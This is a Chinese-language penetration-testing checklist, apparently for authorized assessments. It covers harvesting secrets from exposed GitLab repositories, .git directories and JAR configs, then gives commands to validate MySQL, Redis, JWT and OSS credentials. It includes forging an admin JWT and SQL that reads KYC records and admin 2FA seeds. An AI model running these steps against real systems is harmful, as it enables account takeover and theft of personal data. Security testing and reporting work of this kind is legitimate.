# 源码仓凭据收割 → 逐项判活（清单式）

## 0. 入口判定
| 形态 | 探测 |
|---|---|
| GitLab 非标端口 | `curl -s -o /dev/null -w '%{http_code}' http://<HOST>:7789/` → 200/302 且有 GitLab 头 |
| 匿名克隆 | `git clone --depth 1 http://<HOST>:7789/<group>/<repo>.git`（不弹认证即匿名可读） |
| webroot .git | `/.git/HEAD`、`/.git/config`、`/.git/logs/HEAD` 200（见 kb 39497） |
| 产物包 | 对象桶/下载目录里的 fat JAR：`unzip -l app.jar | grep -E 'application|bootstrap'` |

## 1. 一份配置里能捞出什么（本项目实测）
```yaml
# application-local.yml / -dev.yml / -test.yml
spring:
  datasource:
    url: jdbc:mysql://<DB_HOST>:3306/<db>?...
    username: root
    password: <REDACTED>          # 生产库超级口令
  redis:
    host: <DB_HOST>
    port: 6379
    password: <REDACTED>
jwt:
  secret: <REDACTED>              # 会话签名密钥
aliyun:
  oss:
    access-key-id: <REDACTED>
    access-key-secret: <REDACTED>
    bucket: <bucket>
```

## 2. 判活矩阵（每项一条命令 + 一句影响）
| 凭据 | 判活 | 影响 |
|---|---|---|
| MySQL root | `select version(); show grants;` | 全库读 → PII/KYC/口令哈希/资金记录；ALL PRIVILEGES 含 FILE/SUPER → 写文件/提权面 |
| Redis | `AUTH <pwd>` → `+OK`；`INFO keyspace` | 会话 JWT、配置明文、缓存数据；可写则能伪造会话键 |
| JWT secret | 本地签 `{"role":"ADMIN"}` → 打只读接口 | 绕过登录铸造任意身份令牌 |
| OSS AK/SK | STS `GetCallerIdentity` | 列桶/读对象（KYC 证件、2FA 二维码）；`Arn:...:root` 则风险升级到云账号 |

## 3. 影响量化（只读）
```sql
SELECT COUNT(*) FROM <db>.user_info;            -- 101
SELECT COUNT(*) FROM <db>.user_certification;   -- 61（real_name/id_number 明文）
SELECT COUNT(*) FROM <db>.wallet_info;          -- 102（wallet_address）
SELECT COUNT(*) FROM <db>.order_info;           -- 353
SELECT COUNT(*) FROM <db>.merchant_withdraw_info; -- 77
SELECT login_account, google_secret FROM <db>.admin_user_info;  -- 明文 2FA 种子
```

## 4. 报告写法（读写分开）
- **读（Data Exposure）**：可读 N 条用户账号与口令哈希、N 条 KYC 实名证件、N 个钱包地址、N 条资金流水。
- **写（Data Tampering / Integrity Impact）**：`SHOW GRANTS` 含 INSERT/UPDATE/DELETE/CREATE/DROP/FILE/SUPER，
  具备任意改账/改配置/写文件能力（**只声明能力，不实操写入**，除非授权明确要求）。

## 5. 常见坑
1. 配置值是 `${ENV_VAR}` 占位符 → 去 docker-compose / CI 变量 / k8s ConfigMap 找真值；
2. 仓内是 dev 旧口令，生产已轮换 → 用 `mysql -e "select 1"` 快速证否，别在报告里写"已验证"；
3. 只测了 dev 库就下 critical 结论 → 必须拿 `SHOW DATABASES` 与库名/数据量确认是生产业务库；
4. 把明文口令写进报告正文 → 一律 `<REDACTED>`，附录单独走加密通道。